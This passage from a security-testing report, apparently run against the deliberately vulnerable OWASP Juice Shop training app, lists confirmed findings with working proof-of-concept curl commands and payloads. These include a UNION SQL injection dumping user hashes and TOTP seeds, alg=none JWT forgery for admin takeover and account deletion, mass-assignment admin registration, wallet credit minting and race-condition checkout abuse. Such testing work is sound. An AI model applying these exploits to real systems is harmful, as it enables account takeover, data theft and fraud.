- **From intent:** Exploit the totpSecret values leaked by GET http://172.17.0.1:3000/rest/user/authentication-details (and embedded in issued JWT payloads) to defeat two-factor authentication: enumerate which accounts have TOTP enabled, generate valid TOTP codes from the exposed secrets to complete login as 2FA-protected users (e.g. admin/wambach), and test whether the totp/totpToken step at POST /rest/user/login can be omitted, replayed, or brute-forced — a broken-authentication mechanism distinct from the password-reset, alg=none JWT-forgery, and mass-assignment routes already covered.

The 2FA flow of Juice Shop 20.3.0 is fully defeatable with two independent data leaks, neither of which requires knowing the victim's password.

1) Login for a TOTP-enabled account returns HTTP 401 {"status":"totp_token_required","data":{"tmpToken":"<RS256 JWT>"}} where the payload is {"userId":10,"type":"password_valid_needs_second_factor_token"}. /rest/2fa/verify accepts that tmpToken as the sole proof of a passed first factor; the JWT signature is NOT enforced — a forged header {"typ":"JWT","alg":"none"} with an edited userId (user 10 = wurstbrot) and empty signature is accepted (any tampered-but-original-signature token or garbage is rejected with 401, so only the alg=none branch is broken).

2) The TOTP seed for wurstbrot is exposed by the /rest/products/search UNION SQL injection (GET /rest/products/search?q=x'))%20UNION%20SELECT%20id,email,password,role,totpSecret,...%20FROM%20Users--), even though GET /rest/user/authentication-details masks the field as "****" for the same account. With the seed IFTXE3SPOEYVURT2MRYGI52TKJ4HC3KH a standard RFC-6238 SHA1/6-digit/30s code is computed locally.

Chaining them: POST /rest/2fa/verify {"tmpToken": <forged alg=none, userId=10>, "totpToken": <code from leaked seed>} returns HTTP 200 with the complete authentication token for wurstbrot@juice-sh.op (id 10, role admin, bid 16) — full admin account takeover with neither the password nor the second factor belonging to the attacker. A wrong code with the same forged tmpToken returns 401, so the real TOTP secret is what completes the chain.

Weaknesses observed in the same mechanism: the TOTP code is replayable (the identical tmpToken+totpToken pair returned HTTP 200 twice, and again after 25 failures), the validation window is ±1 step (codes at counter-1, counter and counter+1 accepted, ±2 rejected), and there is no rate limiting or lockout on /rest/2fa/verify (25 consecutive wrong codes then a valid one still succeeded), making an online 10^6 brute force feasible for accounts without a leaked seed.

**PoC:**

```
# 0) control: admin account has no TOTP; only wurstbrot does
GET /rest/products/search?q=x'))%20UNION%20SELECT%20id,email,password,role,totpSecret,'6','7','8','9','10'%20FROM%20Users--
-> {"id":10,...,"deluxePrice":"IFTXE3SPOEYVURT2MRYGI52TKJ4HC3KH"}

# 1) register+enable 2FA on an attacker account to map the flow, then observe the 2FA gate on any TOTP user
POST /rest/user/login {"email":"totp219@test.local","password":"TotpTest219!"}
-> HTTP 401 {"status":"totp_token_required","data":{"tmpToken":"eyJ0eXAi...userId":35...}}

# 2) forge an alg=none tmpToken for the admin wurstbrot (id 10)
python3 -c 'import forge;print(forge.forge_tmp(10))'
-> eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJ1c2VySWQiOjEwLCJ0eXBlIjoicGFzc3dvcmRfdmFsaWRfbmVlZHNfc2Vjb25kX2ZhY3Rvcl90b2tlbiIsImlhdCI6MTc5MzM3MTgzNn0.

# 3) compute TOTP from the SQLi-leaked seed and verify
curl -s -X POST http://172.17.0.1:3000/rest/2fa/verify -H 'Content-Type: application/json' \
  -d '{"tmpToken":"<alg=none userId=10>","totpToken":"<totp from IFTXE3SPOEYVURT2MRYGI52TKJ4HC3KH>"}'
-> HTTP 200 {"authentication":{"token":"...", "bid":16}} with payload data.id=10, email=wurstbrot@juice-sh.op, role="admin"

# negative controls
forged token + wrong code 111111 -> HTTP 401 ; tampered-signature token -> HTTP 401 ; garbage -> HTTP 401
```

### #234 — No rate limiting or account lockout on POST /rest/user/login — 240 failed attempts at ~96 req/s on one account, valid login still accepted

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken anti-automation on http://172.17.0.1:3000 by probing whether the /rest/captcha captchaId can be fetched once and replayed to bypass the /api/Feedbacks and review submit controls, and whether POST /rest/user/login enforces any rate limiting/account lockout against password brute forcing — a class distinct from the credential-cracking and injection routes already running.

POST /rest/user/login on http://172.17.0.1:3000 enforces no throttling, delay, captcha, back-off or account lockout. 40 sequential failures followed by 200 concurrent failures (25 workers, ~96 req/s sustained) against the same account all returned 401 "Invalid email or password." with no 429, no Retry-After / RateLimit-* headers, and no progressive latency increase (mean 11 ms, max 14 ms). Immediately afterwards the correct credential admin@juice-sh.op/admin123 still returned 200 with a valid RS256 JWT, proving no account suspension. Combined with the plaintext-answer, replayable /rest/captcha (see companion finding) and the MD5 password hashes leaked by the /rest/products/search SQLi (finding 180), an attacker can perform unlimited offline/online password guessing against every account, including admin. The endpoint is also a constant-response oracle (identical 401 body for nonexistent vs existing email), so although it does not leak user existence, it also provides no friction to bulk guessing.

**PoC:**

```
for i in 0..39: POST /rest/user/login {"email":"admin@juice-sh.op","password":"wrongpwNNN"} -> 401 "Invalid email or password." (0.009-0.014s each)
200 concurrent failed logins (25 threads):
  -> Counter({401: 200}) in 2.09s = 95.6 req/s, response headers contain no RateLimit-*/Retry-After
POST /rest/user/login {"email":"admin@juice-sh.op","password":"admin123"} -> 200 {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9..."}}
  (i.e. the account is neither locked nor slowed after 240 failures)
Script: intent_207/poc_anti_automation.py
```

### #233 — CAPTCHA bypass by trivial replay: /rest/captcha discloses the answer and captchaId is never consumed, allowing unlimited /api/Feedbacks submissions

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test broken anti-automation on http://172.17.0.1:3000 by probing whether the /rest/captcha captchaId can be fetched once and replayed to bypass the /api/Feedbacks and review submit controls, and whether POST /rest/user/login enforces any rate limiting/account lockout against password brute forcing — a class distinct from the credential-cracking and injection routes already running.

Broken anti-automation on http://172.17.0.1:3000 (Juice Shop 20.3.0). GET /rest/captcha both (a) returns the solved answer in plaintext and (b) issues a captchaId that is validated with a read-only Captcha.findOne (build/routes/captcha.js:33) and is therefore never deleted/consumed. A single fetched pair can be replayed indefinitely, serially and in parallel, so the only anti-automation control protecting POST /api/Feedbacks is defeated and feedback spam / stored-content injection (feedback comments are rendered into innerHTML, see fact 185/191) can be scripted without limit. A wrong answer to an existing captchaId is correctly rejected (401 "Wrong answer to CAPTCHA"), and an unissued captchaId returns 401, confirming the check is a reusable value comparison rather than a one-time token. Omitting captchaId entirely raises an unhandled 500 Sequelize stack trace ("WHERE parameter \"captchaId\" has invalid \"undefined\" value"), a bonus error-disclosure.

**PoC:**

```
1) GET /rest/captcha
   -> 200 {"captchaId":5,"captcha":"3+5+2","answer":"10"}   <-- answer disclosed
2) Replay the SAME captchaId/answer 5x serially:
   POST /api/Feedbacks {"comment":"replay207-N","rating":5,"captchaId":5,"captcha":"10"}
   -> 201 {"status":"success","data":{"id":11..15,...}}  (all five accepted)
3) Replay the SAME pair 20x in parallel (ThreadPoolExecutor, 20 workers):
   -> 201 x20
4) Control checks:
   {"captchaId":5,"captcha":"999"} -> 401 Wrong answer to CAPTCHA
   {"captchaId":9999,"captcha":"10"} -> 401 Wrong answer to CAPTCHA
   {"comment":"x","rating":1} (captchaId omitted) -> 500 Sequelize stack trace
   Subsequent GET /rest/captcha returns captchaId 6 (rows never consumed/deleted).
Script: intent_207/poc_anti_automation.py
```

### #232 — Wallet balance is client-controlled: PUT /rest/wallet/balance credits any attacker-chosen amount using only the id of a self-created card

- **Severity:** high
- **State:** confirmed
- **From intent:** Test time-of-check/time-of-use race conditions and request-concurrency abuse on http://172.17.0.1:3000 by firing many parallel requests at the money/entitlement flows that the business-logic findings (209 deluxe-without-payment, 208 negative-quantity, 210 paymentless checkout) already showed are weakly validated — POST /rest/deluxe-membership, POST /rest/wallet/balance top-up, coupon redemption and POST /rest/basket/{id}/checkout — to see whether simultaneous processing yields double-spent wallet balance, a reused single-use coupon, multiple deluxe entitlements, or duplicate/overlapping orders, a concurrency mechanism distinct from the single-request business-logic, anti-automation and mass-assignment work already running.

The digital-wallet top-up endpoint trusts the request body completely. The SPA calls PUT /rest/wallet/balance with {balance: <amount>, paymentId: <card id>}, and the server simply adds the submitted balance to the current wallet balance after checking only that paymentId maps to a card record owned by the caller. There is no charge authorisation, no amount validation (negatives accepted) and no link to /api/Payments, which is not even a registered route. Any registered user can therefore mint unlimited store credit: create a card with any fake number (POST /api/Cards accepts 4242424242424242), then PUT {"balance": 985, "paymentId": 7}. paymentIds of other records (1,2,3,999) or the raw card number are correctly rejected with 402 "Payment not accepted.", which confirms the only gate is card-id ownership, not a real payment. This is the credit-minting counterpart to the already-reported deluxe-without-payment business-logic issue and makes the wallet-payment checkout path (and its "$-fund" bonus) free.

**PoC:**

```
TOKEN=$(login race212_1793371710@test.local)
POST /api/Cards {"fullName":"Race Card","cardNum":"4242424242424242","expMonth":1,"expYear":2099} -> 201 {"id":7,...}
GET /rest/wallet/balance -> {"status":"success","data":15.03}
PUT /rest/wallet/balance {"balance":985,"paymentId":7} -> 200 {"status":"success","data":985}
GET /rest/wallet/balance -> {"status":"success","data":1000.03}
PUT /rest/wallet/balance {"balance":-670,"paymentId":7} -> 200 ; GET -> 1.83  (negative amounts also accepted)
PUT /rest/wallet/balance {"balance":10,"paymentId":1} -> 402 {"status":"error","message":"Payment not accepted."}; same for paymentId 2/3/0/999 and for the raw card number.
```

### #230 — Checkout endpoint has no concurrency control: 30 parallel requests convert one basket into 30 duplicate orders (TOCTOU / missing idempotency)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test time-of-check/time-of-use race conditions and request-concurrency abuse on http://172.17.0.1:3000 by firing many parallel requests at the money/entitlement flows that the business-logic findings (209 deluxe-without-payment, 208 negative-quantity, 210 paymentless checkout) already showed are weakly validated — POST /rest/deluxe-membership, POST /rest/wallet/balance top-up, coupon redemption and POST /rest/basket/{id}/checkout — to see whether simultaneous processing yields double-spent wallet balance, a reused single-use coupon, multiple deluxe entitlements, or duplicate/overlapping orders, a concurrency mechanism distinct from the single-request business-logic, anti-automation and mass-assignment work already running.

POST /rest/basket/{id}/checkout performs the basket-to-order conversion without any locking or idempotency token. The basket's BasketItems are read, an order is written, and only afterwards are the items deleted (stack: /juice-shop/build/routes/order.js:106 for the Quantity.update step), so requests that arrive in the same window each see a full basket and each create a complete order. Firing N simultaneous requests for the same basket therefore yields N orders from a single set of items, inflating order history, consuming delivery/bonus logic N times, and (where a payment method with a stale/checked balance is used) letting the pre-debit balance check be evaluated concurrently. A single-user basket of 5× product 1 was successfully checked out 30 times in one burst.

**PoC:**

```
Script work212/race_checkout.py releases N raw-socket requests simultaneously via threading.Barrier.
1) POST /rest/user/login race212_1793371710@test.local -> bid 12; POST /rest/wallet/balance top-up; POST /api/BasketItems {"ProductId":1,"BasketId":12,"quantity":5} -> item id 16.
2) python3 race_checkout.py 30 POST /rest/basket/12/checkout '{"couponData":null,"orderDetails":{"paymentId":"wallet","addressId":1,"deliveryMethodId":1}}'
   -> "N = 30 statuses: {200: 30}" and 30 distinct confirmations:
      99a9-fe5a81840f05b59d, 99a9-038f6884c5dd2ac2, 99a9-d2549488ed9be56c, ... 99a9-0a1fb6aa0f956b9c
3) GET /rest/order-history -> 31 orders (one prior + 30 new), each with its own _id:
   {"orderId":"99a9-fe5a81840f05b59d","totalPrice":4.97,...} ... {"orderId":"99a9-0a1fb6aa0f956b9c",...}
4) GET /rest/wallet/balance: 1000.03 before -> 671.83 after (30 × 10.94 debited), i.e. the wallet was charged per accepted order; the duplicate-order creation itself is the reproduced impact.
```

### #228 — GDPR data-export DSAR endpoint leaks any user's personal data (orders, reviews, memories, e-mail) via forged unsigned JWT

- **Severity:** high
- **State:** confirmed
- **From intent:** Test the GDPR/privacy data-export and data-erasure flows of http://172.17.0.1:3000 — POST /rest/user/data-export and any /rest/user/erasure-request endpoint — for broken object-level authorization by attempting to export or erase other users' personal data via user/basket-ID manipulation and JWT-subject mismatch, a privacy-data IDOR mechanism not covered by the existing /api/Users and basket IDOR work.

POST /rest/user/data-export (the GDPR/DSAR export used by the /privacy-security/data-export page) derives the exported person entirely from the bearer JWT and performs NO authorization check, and the JWT signature is not verified: a token with header {"alg":"none"} and an empty signature is accepted. Flipping data.id / data.email / bid in an unsigned token returns another user's personal data.

Two distinct sub-flaws were observed in how the body of the export is assembled:
- When the token payload is internally consistent (data.email matches the row identified by data.id), the export returns that user's full DSAR record: e-mail, memories (imageUrl + caption), orders (orderId, totalPrice, per-product quantities/prices, bonus, eta) and reviews (author email + message). Forged unsigned token {data.id:1, data.email:"admin@juice-sh.op"} returned admin's export: email admin@juice-sh.op, 2 orders (5267-fc1f115987f1153a totalPrice 8.96; 5267-beda00be879ad13e totalPrice 26.97) and 3 reviews — with no admin credentials used.
- When the token claims are inconsistent (e.g. data.id=33 but data.email="bender@juice-sh.op"), the JSON output's e-mail field is taken from the token claim while username/memories/orders/reviews are fetched by data.id, so the export is also a user-enumeration gadget: token {data.id:33, data.email:"bender@juice-sh.op"} returned bender's review texts/author ("Fry liked it too.", productId 6 ...) and token {data.id:4,...} returned user 4's memories (magn(et)ificent!-1571814229653.jpg).

Attack chain used: no login at all — craft unsigned JWT -> POST /rest/user/data-export {"format":"json"} -> full PII in userData. Extra body parameters (UserId, userId, id, user, email, bid, OrderId) are ignored; only the token claims matter.

Contrast / controls: without any Authorization header the route returns 401 {"status":"error","message":"Cannot read properties of undefined (reading 'data')"}; GET on the route is 500 "Unexpected path" (POST only). Unauthenticated erasure is covered by finding 224; the /rest/user/erasure-request endpoint does not exist on this build (500 "Unexpected path" for POST/GET/PUT/DELETE on all path variants), so the erasure flow could only be exercised through DELETE /api/Users/{id}.

**PoC:**

```
# token: {"alg":"none","typ":"JWT"} . {"data":{"id":1,"email":"admin@juice-sh.op","role":"customer",...},"bid":1} . (empty signature)
curl -s -X POST http://172.17.0.1:3000/rest/user/data-export \
  -H "Authorization: Bearer $(python3 forge2.py 1 admin@juice-sh.op)" \
  -H 'Content-Type: application/json' -d '{"format":"json"}'
# -> 200 {"userData":"{\n  \"username\": \"\",\n  \"email\": \"admin@juice-sh.op\",\n  \"memories\": [...],\n  \"orders\": [{\"orderId\": \"5267-fc1f115987f1153a\",\"totalPrice\": 8.96, ...}],\n  \"reviews\": [...]}","confirmation":"Your data export will open in a new Browser window."}
# signer never used; identical result with data.id=4 (another user's memories) and data.email=bender@juice-sh.op (that user's review texts)
```

### #224 — Unsigned (alg=none) JWTs are accepted, allowing deletion (GDPR erasure) of arbitrary users' accounts via DELETE /api/Users/{id}

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test the GDPR/privacy data-export and data-erasure flows of http://172.17.0.1:3000 — POST /rest/user/data-export and any /rest/user/erasure-request endpoint — for broken object-level authorization by attempting to export or erase other users' personal data via user/basket-ID manipulation and JWT-subject mismatch, a privacy-data IDOR mechanism not covered by the existing /api/Users and basket IDOR work.

The application does not verify JWT signatures on the account-write routes. A token with header {"alg":"none","typ":"JWT"} and an empty signature ("<b64header>.<b64payload>.") is accepted, and DELETE /api/Users/{id} performs a functional delete of ANY user id regardless of the token subject or role (no ownership/role check, no matching between token data.id and the target id). This gives both full authentication bypass (no signature, no valid credentials) and broken object-level authorization on the erasure of personal data: an attacker can destroy arbitrary user accounts, i.e. perform data erasure of other users' personal data.

Reproduction (all in run i214, http://172.17.0.1:3000):
1) forge2.py builds an unsigned token with payload {"data":{"id":<any>,"email":"<any>","role":"customer",...},"bid":<any>,"iat":<now>}.
2) DELETE /api/Users/33 with a token whose data.id=1/admin -> 200 {"status":"success","data":{}}; subsequent GET /api/Users/33 (signed admin token) -> 404 and login as that user -> 401 "Invalid email or password" (account gone).
3) DELETE /api/Users/34 with a token whose data.id=33 / role=customer (i.e. a different subject than the deleted account) -> 200 {"status":"success","data":{}}; login as erasB214@test.local -> 401. Confirms cross-user, cross-subject erasure.
4) Control/contrast: the same DELETE /api/Users/{id} with a normally signed token from /rest/user/login returns 401 "UnauthorizedError: error:1E08010C:DECODER routines::unsupported" — so the signed path is broken while the unsigned path succeeds, which isolates the flaw to token verification rather than to a legitimate admin workflow. DELETE /api/Users/99999 -> 404 {"message":"Not Found"}, i.e. deletions reported 200 are genuine row deletes.

Note: the intended /rest/user/erasure-request endpoint (hard-coded in main.js as POST host+/rest/user/erasure-request) does not exist on this build — every method/path variant returns 500 "Unexpected path", so the GDPR erasure UI is non-functional here; the practical erasure vector is DELETE /api/Users/{id} with an unsigned token.

**PoC:**

```
# unsigned admin-subject token
T=$(python3 forge2.py 1 admin@juice-sh.op)   # header {"alg":"none"} + empty signature
curl -s -X DELETE "http://172.17.0.1:3000/api/Users/33" -H "Authorization: Bearer $T"
# -> 200 {"status":"success","data":{}}
curl -s "http://172.17.0.1:3000/api/Users/33" -H "Authorization: Bearer $ADMIN_SIGNED"   # -> 404
curl -s -X POST http://172.17.0.1:3000/rest/user/login -d '{"email":"erasA214@test.local","password":"Passw0rd214!"}' -H 'Content-Type: application/json'   # -> 401 Invalid email or password
# subject mismatch also works: token data.id=33 (customer) deletes user 34
curl -s -X DELETE "http://172.17.0.1:3000/api/Users/34" -H "Authorization: Bearer $T_cust_subject"   # -> 200
# signed token on the same route -> 401 UnauthorizedError: error:1E08010C:DECODER routines::unsupported
```

### #216 — Mass-assignment privilege escalation: self-registration accepts role="admin" and deluxeToken, creating an admin account

- **Severity:** high
- **State:** confirmed
- **From intent:** Test mass-assignment / parameter-injection privilege escalation on http://172.17.0.1:3000 by submitting extra fields such as role:"admin" and deluxeToken in self-registration (POST /api/Users) and in profile updates (PUT /api/Users/{id}), then re-authenticating to check whether the new account gains admin privileges — a distinct broken-access-control mechanism not covered by the existing product-authorization or basket IDOR work.

POST /api/Users (self-registration) binds the full JSON body to the user model without an allow-list, so an attacker can inject privileged fields. Registering with the extra fields role:"admin" and deluxeToken:"masstesttoken206" returned 201 and the account was created as an administrator: the response and subsequent reads show role:"admin", deluxeToken:"masstesttoken206" and profileImage "/assets/public/images/uploads/defaultAdmin.png". Re-authenticating via POST /rest/user/login issued an RS256 JWT whose payload data.role is "admin" (id 28), and GET /api/Users/28 confirms the role/deluxeToken are persisted in the database. This is a vertical privilege escalation from anonymous visitor to admin without any authorization check (CWE-915 mass assignment / CWE-269 improper privilege management). Control test: PUT /api/Products/59 with the same token succeeds (200), so the issue is specific to the unvalidated registration body. Note: the profile-update vector PUT /api/Users/{id} could not be exercised because that route (like DELETE /api/Users/{id}) returns 401 UnauthorizedError: error:1E08010C:DECODER routines::unsupported for every valid JWT, i.e. the endpoint is non-functional in this deployment.

**PoC:**

```
CRAFTED REGISTRATION BODY (reg_admin.json):
{"email":"ma206@test.local","password":"Passw0rd!206","passwordRepeat":"Passw0rd!206","securityQuestion":{"id":1,"question":"Your eldest siblings middle name?"},"securityAnswer":"test","role":"admin","deluxeToken":"masstesttoken206"}

1) curl -i -X POST http://172.17.0.1:3000/api/Users -H 'Content-Type: application/json' --data @reg_admin.json
   -> HTTP/1.1 201 Created
   -> {"status":"success","data":{...,"profileImage":"/assets/public/images/uploads/defaultAdmin.png","id":28,"email":"ma206@test.local","role":"admin","deluxeToken":"masstesttoken206",...}}

2) curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"ma206@test.local","password":"Passw0rd!206"}'
   -> HTTP 200; decoded JWT payload: {"data":{"id":28,"email":"ma206@test.local","role":"admin","deluxeToken":"masstesttoken206","profileImage":"/assets/public/images/uploads/defaultAdmin.png",...},"bid":9}

3) curl -s http://172.17.0.1:3000/api/Users/28 -H "Authorization: Bearer $ADMIN_TOKEN"
   -> {"status":"success","data":{"id":28,"email":"ma206@test.local","role":"admin","deluxeToken":"masstesttoken206",...}}
```

### #211 — Product review workflow abuse: forged author (impersonating admin), unlimited reviews per user, reviews on nonexistent products

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test business-logic vulnerabilities on http://172.17.0.1:3000 by manipulating basket quantities/prices, abusing coupon or discount application, exploiting checkout/order and product-review workflows, and probing for negative quantities, integer issues, and multi-step workflow bypass that are not covered by the injection, auth, or misconfiguration routes.

PUT /rest/products/{id}/reviews performs no validation of the review author against the authenticated JWT, no check that the target product exists, and no rate limiting or one-review-per-user enforcement. In one session a customer posted three reviews for the same product (all 201 success), posted a review against non-existent product id 99999 (201 success), and posted a review with author "admin@juice-sh.op" which is stored and served back verbatim as an admin-authored review — i.e. review/rating integrity can be forged at will. Combined with the previously confirmed unescaped HTML storage in the same field, this is a full review-workflow abuse primitive.

**PoC:**

```
for i in 1 2 3; do curl -s -X PUT http://172.17.0.1:3000/rest/products/2/reviews -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d "{\"message\":\"bl182 review $i\",\"author\":\"bl182\"}" -w ' HTTP:%{http_code}\n'; done
 -> HTTP:201 x3
curl -s -X PUT http://172.17.0.1:3000/rest/products/99999/reviews -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"message":"x","author":"bl182"}' -> 201 {"status":"success"}   # product does not exist
curl -s -X PUT http://172.17.0.1:3000/rest/products/2/reviews -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"message":"spoofed","author":"admin@juice-sh.op"}' -> 201
curl -s http://172.17.0.1:3000/rest/products/2/reviews -> ... "bl182 | bl182 review 1/2/3", "admin@juice-sh.op | spoofed"
```

### #210 — Checkout creates orders with nonexistent paymentId/addressId/deliveryMethodId and no payment authorization

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test business-logic vulnerabilities on http://172.17.0.1:3000 by manipulating basket quantities/prices, abusing coupon or discount application, exploiting checkout/order and product-review workflows, and probing for negative quantities, integer issues, and multi-step workflow bypass that are not covered by the injection, auth, or misconfiguration routes.

The checkout workflow does not validate the referenced payment method, delivery address, or delivery method. POST /rest/basket/{id}/checkout with orderDetails {"paymentId":"999","addressId":"999","deliveryMethodId":"999"} (all non-existent IDs) returns HTTP 200 with an orderConfirmation, and the resulting order stores paymentId 999 / addressId 999 / deliveryPrice 0 / eta "5". No payment authorization or amount check is performed at order creation, and no server-side state machine prevents ordering with zero-value lines or duplicate/nonsensical checkout data. Combined with the negative-quantity flaw this gives full control over order totals and payment records.

**PoC:**

```
curl -s -X POST http://172.17.0.1:3000/rest/basket/8/checkout -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"couponData":null,"orderDetails":{"paymentId":"999","addressId":"999","deliveryMethodId":"999"}}'
 -> 200 {"orderConfirmation":"b5fa-3047433da16adb4c"}
curl -s http://172.17.0.1:3000/rest/track-order/b5fa-3047433da16adb4c
 -> {"paymentId":"999","addressId":"999","totalPrice":0,"deliveryPrice":0,"eta":"5","delivered":false,...}
```

### #209 — Deluxe membership granted without payment (wallet balance 2 vs. 49 EUR price) — business-logic privilege escalation

- **Severity:** high
- **State:** confirmed
- **From intent:** Test business-logic vulnerabilities on http://172.17.0.1:3000 by manipulating basket quantities/prices, abusing coupon or discount application, exploiting checkout/order and product-review workflows, and probing for negative quantities, integer issues, and multi-step workflow bypass that are not covered by the injection, auth, or misconfiguration routes.

POST /rest/deluxe-membership with body {"paymentMode":"deluxe"} on an account whose wallet balance is only 2 returns HTTP 200 "Congratulations! You are now a deluxe member!" together with a new JWT whose payload has role "deluxe" and a non-empty deluxeToken. The membership price (49) is never debited: the wallet balance stays 2 before and after, so the payment step is bypassed simply by choosing paymentMode "deluxe". The role change is persisted, as proven by re-login (fresh token already shows role "deluxe") and by the second upgrade attempt returning 400 "Something went wrong. Please try again!" (already deluxe). This lets any self-registered customer become a deluxe member (paid privilege) for free.

**PoC:**

```
T=$(login as new customer bl182...@test.local)  # user id 27
curl -s http://172.17.0.1:3000/rest/wallet/balance -H "Authorization: Bearer $T"
 -> {"status":"success","data":2}
curl -s -X POST http://172.17.0.1:3000/rest/deluxe-membership -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"paymentMode":"deluxe"}'
 -> 200 {"status":"success","data":{"confirmation":"Congratulations! You are now a deluxe member!","token":"...\"role\":\"deluxe\",\"deluxeToken\":\"5a630c6a0648c9c2fea6...\"..."}}
# token payload after decode: role: deluxe, deluxeToken: 5a630c6a0648c9c2fea6
curl -s -X POST http://172.17.0.1:3000/rest/user/login -d '{"email":"<same>","password":"Passw0rd!23"}' | decode JWT -> role: deluxe, deluxeToken: 5a630c6a0648c9c2fea6
curl -s http://172.17.0.1:3000/rest/wallet/balance -H "Authorization: Bearer $T"
 -> {"status":"success","data":2}   # unchanged, price never charged
Second POST /rest/deluxe-membership -> 400 {"status":"error","error":"Something went wrong. Please try again!"}
```

### #208 — Negative basket quantities accepted and checked out, producing orders with negative total price

- **Severity:** high
- **State:** confirmed
- **From intent:** Test business-logic vulnerabilities on http://172.17.0.1:3000 by manipulating basket quantities/prices, abusing coupon or discount application, exploiting checkout/order and product-review workflows, and probing for negative quantities, integer issues, and multi-step workflow bypass that are not covered by the injection, auth, or misconfiguration routes.

POST /api/BasketItems and PUT /api/BasketItems/{id} accept negative quantity values for any product (no lower bound / sign validation, and no relation to stock or limitPerUser). The negative item is then carried through POST /rest/basket/{id}/checkout, which stores an order whose totalPrice is negative and whose product line totals are negative. This is a classic price-manipulation business-logic flaw: an attacker can offset any purchase cost (and potentially obtain credit/refund semantics) by mixing negative-quantity lines with positive ones. Zero quantity is also accepted. Fractional values (0.5) are accepted at add/update time but make checkout fail with a 500 SequelizeValidationError ("Validation isInt on quantity failed"), i.e. inconsistent validation between create/update and order-processing paths.

**PoC:**

```
1) Login as self-registered customer (user id 27, basket bid 8) and obtain JWT.
2) Add positive + negative lines:
curl -s -X POST http://172.17.0.1:3000/api/BasketItems -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"BasketId":8,"ProductId":1,"quantity":1}'
 -> 200 {"status":"success","data":{"id":9,...,"quantity":1}}
curl -s -X POST http://172.17.0.1:3000/api/BasketItems -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"BasketId":8,"ProductId":2,"quantity":-100}'
 -> 200 {"status":"success","data":{"id":10,"ProductId":2,"BasketId":8,"quantity":-100,...}}
3) Checkout:
curl -s -X POST http://172.17.0.1:3000/rest/basket/8/checkout -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"couponData":null,"orderDetails":{"paymentId":"1","addressId":"1","deliveryMethodId":"1"}}'
 -> 200 {"orderConfirmation":"b5fa-d3c34291bd73638c"}
4) Order persists negative total:
curl -s http://172.17.0.1:3000/rest/track-order/b5fa-d3c34291bd73638c
 -> {"promotionalAmount":"0","totalPrice":-296.02,"products":[{"quantity":1,"id":1,"price":1.99,"total":1.99},{"quantity":-100,"id":2,"price":2.99,"total":-299}],...}
Reproduced again with only a negative line (order b5fa-e8fe93a373b5550f, totalPrice -119.01) and qty 0 line (order b5fa-3047433da16adb4c, totalPrice 0).
Fractional qty: POST quantity 0.5 -> 200; checkout -> 500 "SequelizeValidationError: Validation error: Validation isInt on quantity failed".
```

### #199 — Verbose error handler exposes stack traces and internal filesystem paths

- **Severity:** low
- **State:** confirmed
- **From intent:** Test sensitive data exposure and misconfiguration on http://172.17.0.1:3000 by retrieving the /ftp directory listing and backup/confidential files, exposing logs and stack traces, and reviewing HTTP headers, error handling, and access to the admin/accounting/data-export endpoints.

Every error response renders a full HTML stack trace exposing absolute server filesystem paths, source file names and exact line numbers, plus the framework banner "OWASP Juice Shop (Express ^4.22.1)". This occurs on 403 (file filter), 404 (missing file) and 500 (bad route) responses, e.g. /ftp/index.html leaks /juice-shop/build/routes/fileServer.js:68:18, /rest/order-history leaks /juice-shop/build/routes/orderHistory.js:55:18, and /rest/user/data-export leaks /juice-shop/build/routes/angular.js:18:18 and /juice-shop/build/lib/utils.js:239:26. Verbose error handling aids reconnaissance (exact module layout, Express version) and reveals that the errorhandler middleware is enabled in production.

**PoC:**

```
curl -s http://172.17.0.1:3000/ftp/index.html     # 403 body: "<h2><em>403</em> Error: Only .md and .pdf files are allowed!</h2> ... at verify (/juice-shop/build/routes/fileServer.js:68:18)"
curl -s http://172.17.0.1:3000/rest/order-history  # 500 body: "at /juice-shop/build/routes/orderHistory.js:55:18 ... /juice-shop/node_modules/express/lib/router/layer.js:95:5"
curl -s http://172.17.0.1:3000/rest/user/data-export  # 500 body: "at /juice-shop/build/routes/angular.js:18:18 ... at /juice-shop/build/lib/utils.js:239:26"
```

### #198 — Weak unsalted MD5 admin password (admin123) cracked from SQLi-leaked Users table gives full admin account takeover and admin JWT

- **Severity:** critical
- **State:** confirmed
- **From intent:** Exploit the user table leaked by the /rest/products/search SQL injection (finding 180) by cracking the recovered MD5 password hashes (e.g. admin@juice-sh.op : 0192023a7bbd73250516f069df18b500) and authenticating at http://172.17.0.1:3000/rest/user/login to obtain an admin JWT, then exercise admin-only endpoints for privilege escalation, a distinct route from the SQLi login-bypass/IDOR work already running.

The Users table dumped through the /rest/products/search UNION-SQLi (finding 180) stores passwords as unsalted MD5 (admin@juice-sh.op = 0192023a7bbd73250516f069df18b500, demo = fe01ce2a7fbac8fafaed7c982a04e229, plus 23 more). An offline dictionary attack (14,363 candidates: top-common-password list + e-mail local parts + numeric/symbol suffix mangling) recovered admin@juice-sh.op:admin123 and demo:demo. Logging in with the cracked pair at /rest/user/login returns HTTP 200 with a valid RS256 JWT whose payload contains role=admin, id=1, and the user's password hash. This is a complete account takeover of the application's highest-privileged account using only data obtainable from the SQL injection.

**PoC:**

```
1) Dump hashes (existing evidence 1573): GET /rest/products/search?q=x'))+UNION+SELECT+id,email,password,'4','5','6','7','8','9','10'+FROM+Users-- -> {"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500"}
2) Offline crack: python3 crack.py (MD5 dictionary+mangling) -> cracked {"admin@juice-sh.op":"admin123","demo":"demo"}
3) Login: curl -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"admin123"}' -> HTTP 200
